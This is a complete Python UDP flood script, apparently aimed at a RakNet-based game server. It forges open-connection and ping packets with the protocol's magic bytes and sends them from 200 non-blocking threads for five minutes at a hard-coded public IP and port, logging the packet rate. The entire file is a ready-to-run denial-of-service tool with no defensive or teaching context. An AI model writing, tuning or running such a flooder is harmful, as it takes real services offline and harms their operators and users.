import socket, struct, random, time, threading

TARGET   = "34.0.15.248"
PORT     = 13162
DURATION = 300
THREADS  = 200

MAGIC = bytes([0x00,0xff,0xff,0x00,0xfe,0xfe,0xfe,0xfe,
               0xfd,0xfd,0xfd,0xfd,0x12,0x34,0x56,0x78])

def req1():
    p = b'\x05' + MAGIC + b'\x0b'
    return p + b'\x00' * (1200 - len(p) - 4)

def ping():
    return (b'\x01' + struct.pack('>Q', random.getrandbits(64))
            + MAGIC + struct.pack('>Q', random.getrandbits(64)))

def req2():
    return (b'\x07' + MAGIC + b'\x04' + socket.inet_aton(TARGET)
            + struct.pack('>H', PORT) + struct.pack('>H', 1200)
            + struct.pack('>Q', random.getrandbits(64)))

BUILDERS = [req1, req1, req1, req2, req2, ping]
PKTS = [random.choice(BUILDERS)() for _ in range(8000)]
N = len(PKTS)

sent = 0
lock = threading.Lock()
stop = threading.Event()
addr = (TARGET, PORT)

def flood(tid):
    global sent
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 * 1024 * 1024)
    sock.setblocking(False)

    send = sock.sendto
    i = (tid * 7919) % N
    local = 0

    while not stop.is_set():
        try:
            send(PKTS[i], addr)
            local += 1
            i += 1
            if i >= N:
                i = 0
        except BlockingIOError:
            pass
        except OSError:
            pass

    with lock:
        sent += local

def stats():
    start = time.time()
    prev = 0
    while not stop.is_set():
        time.sleep(5)
        cur = sent
        print(f"[*] {time.time()-start:.0f}s | {cur:,} | {(cur-prev)/5:,.0f} pps", flush=True)
        prev = cur

print(f"[*] {TARGET}:{PORT} | {THREADS} thr | {DURATION}s", flush=True)
threading.Thread(target=stats, daemon=True).start()

ts = [threading.Thread(target=flood, args=(i,), daemon=True) for i in range(THREADS)]
for t in ts:
    t.start()

time.sleep(DURATION)
stop.set()
for t in ts:
    t.join(timeout=2)
print(f"[*] done — {sent:,}", flush=True)
